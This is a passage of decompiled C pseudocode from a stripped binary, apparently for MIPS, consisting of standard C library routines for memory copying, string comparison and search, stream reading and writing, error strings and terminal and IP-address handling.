    if (*pcVar16 != 'm') {
      return -1;
    }
    param_1[8] = 0x14;
    param_1[7] = 0;
  }
  puVar2 = PTR_FUN_00469090;
  iVar11 = 0;
  if ((int)uVar18 < 1) {
    *(undefined1 *)((int)param_1 + 0x26) = 1;
    (*(code *)puVar2)(param_1 + 10,local_60 + 2,param_1[7] << 2);
    goto LAB_0040f5d0;
  }
  bVar1 = true;
  do {
    if (bVar1) {
      uVar12 = local_60[iVar11 + 3];
      *(char *)((int)param_1 + iVar11 + 0x24) = (char)uVar12;
      uVar12 = uVar12 & 0xff;
    }
    else {
      uVar12 = (iVar11 + local_60[5]) - 2;
    }
    if (((int)uVar18 < (int)uVar12) && (uVar18 = uVar12, 9 < (int)uVar12)) {
      return -1;
    }
    uVar15 = local_60[iVar11];
    if (uVar15 != 8) {
      iVar3 = iVar11 * 4;
      if ((param_1[uVar12 + 9] != 8) && (param_1[uVar12 + 9] != uVar15)) {
        pcVar17 = (code *)(PTR_LAB_00468b60 + -0x1010);
        iVar4 = (*pcVar17)();
        iVar5 = (*pcVar17)(uVar15);
        iVar3 = iVar11 << 2;
        if (iVar5 < iVar4) goto LAB_0040f590;
      }
      param_1[uVar12 + 9] = *(int *)((int)local_60 + iVar3);
    }
LAB_0040f590:
    iVar11 = iVar11 + 1;
    bVar1 = iVar11 < 3;
    if (param_1[7] + 2 <= iVar11) {
LAB_0040f5d0:
      param_1[6] = uVar18;
      if ((param_1[4] & 0x80U) == 0) {
        *param_1 = (int)(pcVar16 + 1);
      }
      else {
        *param_1 = *param_1 + ((int)pcVar16 - (int)local_48) * 4;
      }
      return param_1[7] + 2;
    }
  } while( true );
}

// ---- FUN_0040f650 @ 0040f650 ----

void FUN_0040f650(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  undefined4 local_res8;
  undefined4 local_resc;
  
  local_res8 = param_3;
  local_resc = param_4;
  (*(code *)PTR_FUN_00468f94)(param_1,param_2,&local_res8);
  return;
}

// ---- FUN_0040f6a0 @ 0040f6a0 ----

void FUN_0040f6a0(int param_1,undefined4 param_2,undefined4 param_3)

{
  undefined2 local_60;
  undefined1 local_5e;
  undefined4 local_5c;
  int local_58;
  int local_54;
  int local_50;
  int local_4c;
  int local_48;
  int local_44;
  undefined4 local_40;
  undefined4 local_34;
  undefined4 local_2c;
  undefined1 auStack_28 [24];
  
  local_5c = 0xfffffffe;
  local_60 = 0xa1;
  local_2c = 1;
  local_5e = 0;
  local_34 = 0;
  (*(code *)PTR_FUN_00468f5c)(auStack_28);
  local_40 = 0;
  local_58 = param_1;
  local_50 = param_1;
  local_54 = (*(code *)PTR_FUN_00468d40)(param_1);
  local_54 = param_1 + local_54;
  local_4c = local_54;
  local_48 = local_54;
  local_44 = param_1;
  (*(code *)PTR_FUN_004691bc)(&local_60,param_2,param_3);
  return;
}

// ---- FUN_0040f760 @ 0040f760 ----

undefined4 FUN_0040f760(undefined4 param_1,undefined4 param_2,int param_3)

{
  undefined4 uVar1;
  int iVar2;
  undefined1 auStack_28 [16];
  
  iVar2 = *(int *)(param_3 + 0x34);
  if (iVar2 == 0) {
    (*(code *)PTR_FUN_00468fdc)(auStack_28,PTR_FUN_00469164,param_3 + 0x38);
    (*(code *)PTR_FUN_0046934c)(param_3 + 0x38);
  }
  uVar1 = (*(code *)PTR_FUN_00469278)(param_1,param_2,param_3);
  if (iVar2 == 0) {
    (*(code *)PTR_FUN_00469214)(auStack_28,1);
  }
  return uVar1;
}

// ---- FUN_0040f840 @ 0040f840 ----

void FUN_0040f840(void)

{
  undefined *puVar1;
  ushort *puVar2;
  ushort *puVar3;
  ushort *puVar4;
  ushort *puVar5;
  undefined1 auStack_30 [16];
  undefined1 auStack_20 [16];
  
  (*(code *)PTR_FUN_00468fdc)(auStack_30,PTR_FUN_00469164,PTR_DAT_00468e10);
  (*(code *)PTR_FUN_0046934c)(PTR_DAT_00468e10);
  if ((*(int *)PTR_DAT_004693ac == 1) && (0 < *(int *)PTR_DAT_00469104)) {
    (*(code *)PTR_FUN_00468fdc)(auStack_20,PTR_FUN_00469164,PTR_DAT_00468e8c);
    (*(code *)PTR_FUN_0046934c)(PTR_DAT_00468e8c);
    puVar4 = *(ushort **)PTR_PTR_00469130;
    puVar2 = (ushort *)0x0;
    while (puVar5 = puVar2, puVar3 = puVar4, puVar3 != (ushort *)0x0) {
      puVar4 = *(ushort **)(puVar3 + 0x10);
      puVar2 = puVar3;
      if ((*puVar3 & 0x8030) == 0x30) {
        if (puVar5 == (ushort *)0x0) {
          *(ushort **)PTR_PTR_00469130 = puVar4;
        }
        else {
          *(ushort **)(puVar5 + 0x10) = puVar4;
        }
        puVar2 = puVar5;
        if ((*puVar3 & 0x2000) != 0) {
          (*(code *)PTR_FUN_00468d34)();
        }
      }
    }
    (*(code *)PTR_FUN_00469214)(auStack_20,1);
    *(undefined4 *)PTR_DAT_00469104 = 0;
  }
  puVar1 = PTR_FUN_00469214;
  *(int *)PTR_DAT_004693ac = *(int *)PTR_DAT_004693ac + -1;
  (*(code *)puVar1)(auStack_30,1);
  return;
}

// ---- FUN_0040f9d0 @ 0040f9d0 ----

undefined4 FUN_0040f9d0(ushort *param_1)

{
  undefined *puVar1;
  int iVar2;
  ushort *puVar3;
  undefined4 uVar4;
  ushort uVar5;
  undefined1 auStack_28 [16];
  
  if (param_1 == (ushort *)PTR_PTR_00469130) {
    uVar5 = 0;
  }
  else {
    uVar5 = 0x100;
    if (param_1 != (ushort *)0x0) {
      if ((*param_1 & 0x40) == 0) {
        return 0;
      }
      iVar2 = (*(code *)PTR_FUN_00468e9c)();
      if (iVar2 != 0) {
        return 0xffffffff;
      }
      *param_1 = *param_1 & 0xffbf;
      *(undefined4 *)(param_1 + 0xe) = *(undefined4 *)(param_1 + 4);
      return 0;
    }
  }
  (*(code *)PTR_FUN_00468fdc)(auStack_28,PTR_FUN_00469164,PTR_DAT_00468e10);
  uVar4 = 0;
  (*(code *)PTR_FUN_0046934c)(PTR_DAT_00468e10);
  puVar1 = PTR_FUN_00469214;
  *(int *)PTR_DAT_004693ac = *(int *)PTR_DAT_004693ac + 1;
  (*(code *)puVar1)(auStack_28,1);
  (*(code *)PTR_FUN_00468fdc)(auStack_28,PTR_FUN_00469164,PTR_DAT_00468e8c);
  (*(code *)PTR_FUN_0046934c)(PTR_DAT_00468e8c);
  puVar3 = *(ushort **)PTR_PTR_00469130;
  (*(code *)PTR_FUN_00469214)(auStack_28,1);
  for (; puVar3 != (ushort *)0x0; puVar3 = *(ushort **)(puVar3 + 0x10)) {
    if ((*puVar3 & 0x40) != 0) {
      if (*(int *)PTR_DAT_00469084 != 2) {
        (*(code *)PTR_FUN_00468fdc)(auStack_28,PTR_FUN_00469164,puVar3 + 0x1c);
        (*(code *)PTR_FUN_0046934c)(puVar3 + 0x1c);
      }
      if ((((uVar5 | *puVar3) ^ 0x140) & 0x340) == 0) {
        iVar2 = (*(code *)PTR_FUN_00468e9c)(puVar3);
        if (iVar2 == 0) {
          *(undefined4 *)(puVar3 + 0xe) = *(undefined4 *)(puVar3 + 4);
          *puVar3 = *puVar3 & 0xffbf;
        }
        else {
          uVar4 = 0xffffffff;
        }
      }
      if (*(int *)PTR_DAT_00469084 != 2) {
        (*(code *)PTR_FUN_00469214)(auStack_28,1);
      }
    }
  }
  (*(code *)PTR_FUN_0046928c)();
  return uVar4;
}

// ---- FUN_0040fc50 @ 0040fc50 ----

char * FUN_0040fc50(char *param_1,int param_2,ushort *param_3)

{
  int iVar1;
  char *pcVar2;
  char cVar3;
  char *pcVar4;
  
  pcVar4 = param_1;
  if (0 < param_2) {
    do {
      param_2 = param_2 + -1;
      if (param_2 == 0) break;
      pcVar2 = *(char **)(param_3 + 8);
      if (pcVar2 < *(char **)(param_3 + 0xc)) {
        cVar3 = *pcVar2;
        *pcVar4 = cVar3;
        *(char **)(param_3 + 8) = pcVar2 + 1;
      }
      else {
        iVar1 = (*(code *)PTR_FUN_00468e98)(param_3);
        if (iVar1 == -1) {
          if ((*param_3 & 8) != 0) {
            return (char *)0x0;
          }
          break;
        }
        cVar3 = (char)iVar1;
        *pcVar4 = cVar3;
      }
      pcVar4 = pcVar4 + 1;
    } while (cVar3 != '\n');
    if (param_1 < pcVar4) {
      *pcVar4 = '\0';
      return param_1;
    }
  }
  return (char *)0x0;
}

// ---- FUN_0040fd60 @ 0040fd60 ----

int FUN_0040fd60(undefined4 param_1,undefined4 param_2)

{
  int iVar1;
  int iVar2;
  int iVar3;
  
  iVar1 = (*(code *)PTR_FUN_00468d40)();
  iVar2 = (*(code *)PTR_FUN_004691b4)(param_1,1,iVar1,param_2);
  iVar3 = -1;
  if (iVar2 == iVar1) {
    iVar3 = iVar2;
  }
  return iVar3;
}

// ---- FUN_0040fde0 @ 0040fde0 ----

uint FUN_0040fde0(undefined4 param_1,uint param_2,uint param_3,ushort *param_4)

{
  undefined *puVar1;
  int iVar2;
  undefined4 *puVar3;
  uint uVar4;
  
  if (((*param_4 & 0xc0) != 0xc0) && (iVar2 = (*(code *)PTR_FUN_00468db0)(param_4,0x80), iVar2 != 0)
     ) {
    return 0;
  }
  puVar1 = PTR_FUN_00468e48;
  uVar4 = 0;
  if ((param_2 != 0) && (param_3 != 0)) {
    if (param_2 == 0) {
      trap(0x1c00);
    }
    if (0xffffffff / param_2 < param_3) {
      *param_4 = *param_4 | 8;
      puVar3 = (undefined4 *)(*(code *)puVar1)(param_1,0,param_4);
      uVar4 = 0;
      *puVar3 = 0x16;
    }
    else {
      uVar4 = (*(code *)PTR_FUN_00468fb8)(param_1,param_2 * param_3);
      uVar4 = uVar4 / param_2;
      if (param_2 == 0) {
        trap(0x1c00);
      }
    }
  }
  return uVar4;
}

// ---- FUN_0040ff00 @ 0040ff00 ----

uint * FUN_0040ff00(uint *param_1,uint *param_2,uint param_3)

{
  undefined1 uVar1;
  int *piVar2;
  uint *puVar3;
  uint uVar4;
  uint *puVar5;
  uint *puVar6;
  uint uVar7;
  uint uVar8;
  uint uVar9;
  uint uVar10;
  uint uVar11;
  uint uVar12;
  uint uVar13;
  uint uVar14;
  
  puVar3 = param_1;
  uVar4 = param_3;
  if (7 < (int)param_3) {
    if ((((uint)param_2 ^ (uint)param_1) & 3) == 0) {
      uVar7 = -(int)param_2 & 3;
      uVar4 = param_3 - uVar7;
      if (uVar7 != 0) {
        uVar8 = (uint)param_2 & 3;
        piVar2 = (int *)((int)param_2 - uVar8);
        param_2 = (uint *)((int)param_2 + uVar7);
        uVar9 = (uint)param_1 & 3;
        *(uint *)((int)param_1 - uVar9) =
             *(uint *)((int)param_1 - uVar9) & -1 << (4 - uVar9) * 8 |
             (uint)(*piVar2 << uVar8 * 8) >> uVar9 * 8;
        param_1 = (uint *)((int)param_1 + uVar7);
      }
      uVar7 = uVar4 & 0x1f;
      if (uVar7 != uVar4) {
        puVar5 = (uint *)((uVar4 - uVar7) + (int)param_2);
        puVar6 = param_1;
        do {
          uVar4 = *param_2;
          uVar8 = param_2[1];
          uVar9 = param_2[2];
          uVar10 = param_2[3];
          uVar11 = param_2[4];
          uVar12 = param_2[5];
          uVar13 = param_2[6];
          uVar14 = param_2[7];
          param_1 = puVar6 + 8;
          param_2 = param_2 + 8;
          *puVar6 = uVar4;
          puVar6[1] = uVar8;
          puVar6[2] = uVar9;
          puVar6[3] = uVar10;
          puVar6[4] = uVar11;
          puVar6[5] = uVar12;
          puVar6[6] = uVar13;
          puVar6[7] = uVar14;
          puVar6 = param_1;
          uVar4 = uVar7;
        } while (param_2 != puVar5);
      }
      uVar7 = uVar4 & 3;
      if (uVar7 != uVar4) {
        puVar5 = (uint *)((uVar4 - uVar7) + (int)param_2);
        puVar6 = param_1;
        do {
          uVar4 = *param_2;
          param_1 = puVar6 + 1;
          param_2 = param_2 + 1;
          *puVar6 = uVar4;
          puVar6 = param_1;
          uVar4 = uVar7;
        } while (param_2 != puVar5);
      }
    }
    else {
      uVar7 = -(int)param_1 & 3;
      if (uVar7 != 0) {
        uVar8 = *param_2;
        param_2 = (uint *)((int)param_2 + uVar7);
        uVar4 = (uint)param_1 & 3;
        *(uint *)((int)param_1 - uVar4) =
             *(uint *)((int)param_1 - uVar4) & -1 << (4 - uVar4) * 8 | uVar8 >> uVar4 * 8;
        param_1 = (uint *)((int)param_1 + uVar7);
      }
      uVar4 = param_3 - uVar7 & 3;
      puVar5 = (uint *)(((param_3 - uVar7) - uVar4) + (int)param_2);
      puVar6 = param_1;
      do {
        uVar7 = *param_2;
        param_1 = puVar6 + 1;
        param_2 = param_2 + 1;
        *puVar6 = uVar7;
        puVar6 = param_1;
      } while (param_2 != puVar5);
    }
  }
  puVar6 = (uint *)(uVar4 + (int)param_2);
  if (0 < (int)uVar4) {
    do {
      uVar1 = *(undefined1 *)param_2;
      param_2 = (uint *)((int)param_2 + 1);
      *(undefined1 *)param_1 = uVar1;
      param_1 = (uint *)((int)param_1 + 1);
    } while (param_2 != puVar6);
  }
  return puVar3;
}

// ---- FUN_00410040 @ 00410040 ----

uint * FUN_00410040(uint *param_1,uint param_2,int param_3)

{
  bool bVar1;
  uint uVar2;
  uint *puVar3;
  uint *puVar4;
  uint uVar5;
  uint *puVar6;
  uint uVar7;
  
  puVar3 = param_1;
  if (7 < param_3) {
    bVar1 = param_2 != 0;
    param_2 = param_2 & 0xff;
    if (bVar1) {
      param_2 = param_2 | param_2 << 8;
      param_2 = param_2 | param_2 << 0x10;
    }
    uVar7 = -(int)param_1 & 3;
    uVar5 = param_3 - uVar7;
    if (uVar7 != 0) {
      uVar2 = (uint)param_1 & 3;
      *(uint *)((int)param_1 - uVar2) =
           *(uint *)((int)param_1 - uVar2) & -1 << (4 - uVar2) * 8 | param_2 >> uVar2 * 8;
      param_1 = (uint *)((int)param_1 + uVar7);
    }
    uVar7 = uVar5 & 7;
    if (uVar7 != uVar5) {
      puVar6 = (uint *)((uVar5 - uVar7) + (int)param_1);
      puVar4 = param_1;
      do {
        param_1 = puVar4 + 2;
        *puVar4 = param_2;
        puVar4[1] = param_2;
        puVar4 = param_1;
        uVar5 = uVar7;
      } while (param_1 != puVar6);
    }
    param_3 = uVar5 - (uVar5 & 4);
    if ((uVar5 & 4) != 0) {
      *param_1 = param_2;
      param_1 = param_1 + 1;
    }
  }
  puVar4 = param_1;
  if (0 < param_3) {
    do {
      puVar6 = (uint *)((int)puVar4 + 1);
      *(char *)puVar4 = (char)param_2;
      puVar4 = puVar6;
    } while (puVar6 != (uint *)(param_3 + (int)param_1));
  }
  return puVar3;
}

// ---- FUN_004100d0 @ 004100d0 ----

uint * FUN_004100d0(uint *param_1,uint param_2)

{
  byte bVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  uint *puVar5;
  
  param_2 = param_2 & 0xff;
  while (((uint)param_1 & 3) != 0) {
    bVar1 = *(byte *)param_1;
    if (bVar1 == param_2) {
      return param_1;
    }
    param_1 = (uint *)((int)param_1 + 1);
    if (bVar1 == 0) {
      return (uint *)0x0;
    }
  }
  uVar2 = param_2 | param_2 << 8;
LAB_0041011c:
  do {
    puVar5 = param_1;
    uVar4 = *puVar5;
    uVar3 = uVar4 ^ (uVar2 | uVar2 << 0x10);
    param_1 = puVar5 + 1;
    if (((uVar4 + 0x7efefeff ^ ~uVar4) & 0x81010100) == 0) {
      if (((uVar3 + 0x7efefeff ^ ~uVar3) & 0x81010100) == 0) goto LAB_0041011c;
    }
    if (*(byte *)puVar5 == param_2) {
      return puVar5;
    }
    if (*(byte *)puVar5 == 0) {
      return (uint *)0x0;
    }
    if (*(byte *)((int)puVar5 + 1) == param_2) {
      return (uint *)((int)puVar5 + 1);
    }
    if (*(byte *)((int)puVar5 + 1) == 0) {
      return (uint *)0x0;
    }
    if (*(byte *)((int)puVar5 + 2) == param_2) {
      return (uint *)((int)puVar5 + 2);
    }
    if (*(byte *)((int)puVar5 + 2) == 0) {
      return (uint *)0x0;
    }
    if ((byte)*puVar5 == param_2) {
      return (uint *)((int)puVar5 + 3);
    }
    if ((byte)*puVar5 == 0) {
      return (uint *)0x0;
    }
  } while( true );
}

// ---- FUN_004101d0 @ 004101d0 ----

int FUN_004101d0(byte *param_1,byte *param_2)

{
  uint uVar1;
  uint uVar2;
  
  do {
    uVar2 = (uint)*param_1;
    uVar1 = (uint)*param_2;
    param_1 = param_1 + 1;
    param_2 = param_2 + 1;
    if (uVar2 == 0) {
      return -uVar1;
    }
  } while (uVar2 == uVar1);
  return uVar2 - uVar1;
}

// ---- FUN_00410200 @ 00410200 ----

char * FUN_00410200(int *param_1)

{
  int *piVar1;
  int *piVar2;
  
  piVar2 = param_1;
  while (piVar1 = piVar2, ((uint)piVar1 & 3) != 0) {
    piVar2 = (int *)((int)piVar1 + 1);
    if (*(char *)piVar1 == '\0') {
      return (char *)((int)piVar1 - (int)param_1);
    }
  }
  while( true ) {
    do {
      piVar2 = piVar1;
      piVar1 = piVar2 + 1;
    } while ((*piVar2 + 0xfefefeffU & 0x80808080) == 0);
    if (*(char *)piVar2 == '\0') {
      return (char *)((int)piVar2 - (int)param_1);
    }
    if (*(char *)((int)piVar2 + 1) == '\0') {
      return (char *)((int)piVar2 + (1 - (int)param_1));
    }
    if (*(char *)((int)piVar2 + 2) == '\0') break;
    if ((char)*piVar2 == '\0') {
      return (char *)((int)piVar2 + (3 - (int)param_1));
    }
  }
  return (char *)((int)piVar2 + (2 - (int)param_1));
}

// ---- FUN_004102c0 @ 004102c0 ----

int FUN_004102c0(byte *param_1,byte *param_2,uint param_3)

{
  bool bVar1;
  uint uVar2;
  uint uVar3;
  uint uVar4;
  
  uVar4 = param_3 >> 2;
  if (param_3 < 4) {
    uVar3 = 0;
    uVar2 = 0;
  }
  else {
    do {
      uVar2 = (uint)*param_1;
      uVar3 = (uint)*param_2;
      uVar4 = uVar4 - 1;
      if ((uVar2 == 0) || (uVar2 != uVar3)) {
LAB_00410320:
        return uVar2 - uVar3;
      }
      uVar2 = (uint)param_1[1];
      uVar3 = (uint)param_2[1];
      if ((uVar2 == 0) || (uVar2 != uVar3)) goto LAB_00410320;
      uVar2 = (uint)param_1[2];
      uVar3 = (uint)param_2[2];
      if ((uVar2 == 0) || (uVar2 != uVar3)) goto LAB_00410320;
      uVar3 = (uint)param_1[3];
      uVar2 = (uint)param_2[3];
      param_1 = param_1 + 4;
      param_2 = param_2 + 4;
      if ((uVar3 == 0) || (uVar3 != uVar2)) goto LAB_00410370;
    } while (uVar4 != 0);
    param_3 = param_3 & 3;
  }
  do {
    bVar1 = param_3 == 0;
    param_3 = param_3 - 1;
    if (bVar1) {
      return uVar3 - uVar2;
    }
    uVar3 = (uint)*param_1;
    uVar2 = (uint)*param_2;
    param_1 = param_1 + 1;
    param_2 = param_2 + 1;
  } while ((uVar3 != 0) && (uVar3 == uVar2));
LAB_00410370:
  return uVar3 - uVar2;
}

// ---- FUN_00410390 @ 00410390 ----

int FUN_00410390(int param_1,char *param_2,uint param_3)

{
  char cVar1;
  char *pcVar2;
  char *pcVar3;
  uint uVar4;
  
  pcVar2 = (char *)(param_1 + -1);
  if (3 < param_3) {
    uVar4 = param_3 >> 2;
    pcVar3 = pcVar2;
    do {
      cVar1 = *param_2;
      pcVar2 = pcVar3 + 1;
      uVar4 = uVar4 - 1;
      *pcVar2 = cVar1;
      if (cVar1 == '\0') {
LAB_004103f4:
        param_3 = param_3 - ((int)pcVar2 - param_1);
        goto LAB_0041043c;
      }
      cVar1 = param_2[1];
      pcVar2 = pcVar3 + 2;
      *pcVar2 = cVar1;
      if (cVar1 == '\0') goto LAB_004103f4;
      cVar1 = param_2[2];
      pcVar2 = pcVar3 + 3;
      *pcVar2 = cVar1;
      if (cVar1 == '\0') goto LAB_004103f4;
      cVar1 = param_2[3];
      pcVar2 = pcVar3 + 4;
      *pcVar2 = cVar1;
      if (cVar1 == '\0') goto LAB_004103f4;
      param_2 = param_2 + 4;
      pcVar3 = pcVar2;
    } while (uVar4 != 0);
  }
  param_3 = param_3 & 3;
  if (param_3 != 0) {
    do {
      pcVar3 = pcVar2;
      cVar1 = *param_2;
      pcVar2 = pcVar3 + 1;
      param_3 = param_3 - 1;
      *pcVar2 = cVar1;
      param_2 = param_2 + 1;
      if (param_3 == 0) {
        return param_1;
      }
    } while (cVar1 != '\0');
    pcVar2 = pcVar3 + 2;
    do {
      *pcVar2 = '\0';
LAB_0041043c:
      param_3 = param_3 - 1;
      pcVar2 = pcVar2 + 1;
    } while (param_3 != 0);
  }
  return param_1;
}

// ---- FUN_00410450 @ 00410450 ----

int FUN_00410450(int *param_1,int param_2)

{
  int *piVar1;
  int *piVar2;
  int *piVar3;
  int *piVar4;
  int *piVar5;
  
  if (param_2 == 0) {
    return 0;
  }
  piVar2 = (int *)((int)param_1 + param_2);
  piVar4 = param_1;
  if (piVar2 < param_1) {
    piVar2 = (int *)0xffffffff;
  }
  while (piVar3 = piVar4, piVar4 = piVar3, ((uint)piVar3 & 3) != 0) {
    piVar4 = (int *)((int)piVar3 + 1);
    if (*(char *)piVar3 == '\0') {
      if (piVar3 < piVar2) {
        piVar2 = piVar3;
      }
      return (int)piVar2 - (int)param_1;
    }
  }
  while (piVar1 = piVar3, piVar5 = piVar4, piVar1 < piVar2) {
    piVar3 = piVar1 + 1;
    piVar4 = piVar2;
    if (((*piVar1 + 0xfefefeffU & 0x80808080) != 0) &&
       ((((piVar5 = piVar1, *(char *)piVar1 == '\0' ||
          (piVar5 = (int *)((int)piVar1 + 1), *(char *)((int)piVar1 + 1) == '\0')) ||
         (piVar5 = (int *)((int)piVar1 + 2), *(char *)((int)piVar1 + 2) == '\0')) ||
        (piVar5 = (int *)((int)piVar1 + 3), (char)*piVar1 == '\0')))) break;
  }
  if (piVar5 < piVar2) {
    piVar2 = piVar5;
  }
  return (int)piVar2 - (int)param_1;
}

// ---- FUN_00410550 @ 00410550 ----

int FUN_00410550(int param_1,char param_2)

{
  int iVar1;
  int iVar2;
  
  if (param_2 != '\0') {
    iVar1 = 0;
    while( true ) {
      iVar2 = (*(code *)PTR_FUN_00468b70)(param_1,param_2);
      if (iVar2 == 0) break;
      param_1 = iVar2 + 1;
      iVar1 = iVar2;
    }
    return iVar1;
  }
  iVar1 = (*(code *)PTR_FUN_00468b70)(param_1,0);
  return iVar1;
}

// ---- FUN_004105e0 @ 004105e0 ----

char * FUN_004105e0(char *param_1,char *param_2)

{
  char *pcVar1;
  char cVar2;
  char cVar3;
  char cVar4;
  char *pcVar5;
  char *pcVar6;
  char *pcVar7;
  char *pcVar8;
  
  cVar2 = *param_2;
  if (cVar2 != '\0') {
    param_1 = param_1 + -1;
    do {
      pcVar5 = param_1;
      param_1 = pcVar5 + 1;
      if (*param_1 == '\0') {
        return (char *)0x0;
      }
    } while (*param_1 != cVar2);
    if (param_2[1] != '\0') {
      cVar4 = pcVar5[2];
      pcVar5 = pcVar5 + 2;
      do {
        pcVar7 = pcVar5 + -1;
        if (cVar4 == param_2[1]) {
          cVar4 = param_2[2];
          pcVar8 = param_2 + 2;
          pcVar6 = pcVar5 + 1;
          cVar3 = pcVar5[1];
          while (cVar3 == cVar4) {
            if (cVar4 == '\0') {
              return pcVar7;
            }
            cVar4 = pcVar8[1];
            pcVar1 = pcVar6 + 1;
            pcVar8 = pcVar8 + 2;
            pcVar6 = pcVar6 + 2;
            if (*pcVar1 != cVar4) break;
            if (cVar4 == '\0') {
              return pcVar7;
            }
            cVar4 = *pcVar8;
            cVar3 = *pcVar6;
          }
          if (cVar4 == '\0') {
            return pcVar7;
          }
          cVar4 = *pcVar5;
        }
        while (pcVar7 = pcVar5, cVar4 != cVar2) {
          pcVar7 = pcVar5 + 1;
          if (cVar4 == '\0') {
            return (char *)0x0;
          }
          if (*pcVar7 == cVar2) break;
          pcVar5 = pcVar5 + 2;
          if (*pcVar7 == '\0') {
            return (char *)0x0;
          }
          cVar4 = *pcVar5;
        }
        pcVar5 = pcVar7 + 1;
        cVar4 = *pcVar5;
      } while( true );
    }
  }
  return param_1;
}

// ---- FUN_004106e0 @ 004106e0 ----

undefined4 FUN_004106e0(undefined4 param_1,undefined4 param_2)

{
  (*(code *)PTR_FUN_00469050)();
  return param_2;
}

// ---- FUN_00410730 @ 00410730 ----

int FUN_00410730(uint param_1,int param_2,uint param_3)

{
  int iVar1;
  int *piVar2;
  uint uVar3;
  char *pcVar4;
  int iVar5;
  undefined1 auStack_1f [7];
  
  for (uVar3 = 0; iVar1 = uVar3 + 0x1570, pcVar4 = PTR_s_Success_004691f8, uVar3 < 0x7e;
      uVar3 = uVar3 + 1) {
    if ((byte)PTR_LAB_00468b50[iVar1] == param_1) goto LAB_004107bc;
  }
  uVar3 = 0x7a;
  if (param_1 == 0x46d) {
LAB_004107bc:
    while (uVar3 != 0) {
      if (*pcVar4 == '\0') {
        uVar3 = uVar3 - 1;
      }
      pcVar4 = pcVar4 + 1;
    }
    iVar5 = 0;
    if (*pcVar4 != '\0') goto LAB_00410818;
  }
  iVar1 = (*(code *)PTR_FUN_00469300)
                    (auStack_1f,PTR_LAB_00468b50 + iVar1,(int)param_1 >> 0x1f,param_1,0xfffffff6,0);
  pcVar4 = (char *)(iVar1 + -0xe);
  (*(code *)PTR_FUN_00469090)(pcVar4,PTR_LAB_00468b50 + 0x15f0,0xe);
  iVar5 = 0x16;
LAB_00410818:
  if (param_2 == 0) {
    param_3 = 0;
  }
  iVar1 = (*(code *)PTR_FUN_00468d40)(pcVar4);
  uVar3 = iVar1 + 1U;
  if (param_3 < iVar1 + 1U) {
    iVar5 = 0x22;
    uVar3 = param_3;
  }
  if (uVar3 != 0) {
    (*(code *)PTR_FUN_00469090)(param_2,pcVar4,uVar3);
    *(undefined1 *)(param_2 + uVar3 + -1) = 0;
  }
  if (iVar5 != 0) {
    piVar2 = (int *)(*(code *)PTR_FUN_00468e48)();
    *piVar2 = iVar5;
  }
  return iVar5;
}

// ---- FUN_004108c0 @ 004108c0 ----

void FUN_004108c0(undefined4 param_1,undefined4 param_2)

{
  (*(code *)PTR_FUN_00468db8)(param_1,param_2,PTR_00468b48 + -0x2720);
  return;
}

// ---- FUN_004108e0 @ 004108e0 ----

bool FUN_004108e0(undefined4 param_1)

{
  int iVar1;
  undefined1 auStack_40 [56];
  
  iVar1 = (*(code *)PTR_FUN_004691e0)(param_1,auStack_40);
  return iVar1 == 0;
}

// ---- FUN_00410920 @ 00410920 ----

void FUN_00410920(undefined4 param_1)

{
  (*(code *)PTR_FUN_004690b4)(param_1,0x5405,1);
  return;
}

// ---- FUN_00410940 @ 00410940 ----

int FUN_00410940(undefined4 param_1,undefined4 *param_2)

{
  undefined *puVar1;
  int iVar2;
  undefined4 uVar3;
  undefined4 local_38;
  undefined4 local_34;
  undefined4 local_30;
  undefined4 local_2c;
  undefined1 local_28;
  undefined1 auStack_27 [23];
  
  iVar2 = (*(code *)PTR_FUN_004690b4)(param_1,0x540d,&local_38);
  puVar1 = PTR_FUN_0046918c;
  if (iVar2 == 0) {
    param_2[1] = local_34;
    param_2[2] = local_30;
    param_2[3] = local_2c;
    *(undefined1 *)(param_2 + 4) = local_28;
    *param_2 = local_38;
    uVar3 = (*(code *)puVar1)((int)param_2 + 0x11,auStack_27,0x17);
    (*(code *)PTR_FUN_00469208)(uVar3,0,9);
  }
  return iVar2;
}

// ---- FUN_004109f0 @ 004109f0 ----

undefined4 FUN_004109f0(char *param_1,uint *param_2)

{
  ushort uVar1;
  int iVar2;
  uint uVar3;
  int iVar4;
  uint uVar5;
  
  uVar5 = 0;
  if (param_1 != (char *)0x0) {
    iVar4 = 1;
    while( true ) {
      if (4 < iVar4) {
        if (param_2 == (uint *)0x0) {
          return 1;
        }
        *param_2 = uVar5;
        return 1;
      }
      uVar3 = 0;
      if ((*(ushort *)(*param_1 * 2 + *(int *)PTR_PTR_004693cc) & 8) == 0) break;
      while( true ) {
        iVar2 = (int)*param_1;
        uVar1 = *(ushort *)(iVar2 * 2 + *(int *)PTR_PTR_004693cc);
        if ((uVar1 & 8) == 0) break;
        uVar3 = (uVar3 * 10 + iVar2) - 0x30;
        param_1 = param_1 + 1;
        if (0xff < (int)uVar3) {
          return 0;
        }
      }
      if (iVar4 < 4) {
        if (iVar2 != 0x2e) {
          return 0;
        }
      }
      else if ((iVar2 != 0) && ((uVar1 & 0x20) == 0)) {
        return 0;
      }
      param_1 = param_1 + 1;
      uVar5 = uVar5 << 8 | uVar3;
      iVar4 = iVar4 + 1;
    }
  }
  return 0;
}

// ---- FUN_00410af0 @ 00410af0 ----

undefined4 FUN_00410af0(undefined4 param_1)

{
  undefined4 uVar1;
  undefined4 local_10 [2];
  
  uVar1 = (*(code *)PTR_FUN_00469094)();
  (*(code *)PTR_FUN_00469060)
            (param_1,PTR_00468b48 + -0x2544,PTR_00468b48 + -10000,0x1cc,local_10,uVar1);
  return local_10[0];
}

// ---- FUN_00410b70 @ 00410b70 ----

int FUN_00410b70(int param_1,int *param_2,int param_3,uint param_4,int *param_5,int *param_6)

{
  bool bVar1;
  undefined *puVar2;
  int *piVar3;
  int iVar4;
  int iVar5;
  uint uVar6;
  undefined4 uVar7;
  int *piVar8;
  int iVar9;
  undefined4 local_68;
  undefined1 auStack_64 [16];
  undefined4 local_54;
  int local_50;
  int local_44;
  undefined4 local_40;
  int *local_38;
  uint local_34;
  int local_30;
  
  *param_5 = 0;
  if (param_1 == 0) {
    return 0x16;
  }
  piVar3 = (int *)(*(code *)PTR_FUN_00468e48)();
  iVar9 = *piVar3;
  *piVar3 = 0;
  iVar4 = (*(code *)PTR_FUN_00468f60)(param_1,2,param_2,param_3,param_4,param_5,param_6);
  if (iVar4 == 0) {
    return 0;
  }
  iVar5 = *param_6;
  if ((iVar5 != 1) && (iVar5 != 4)) {
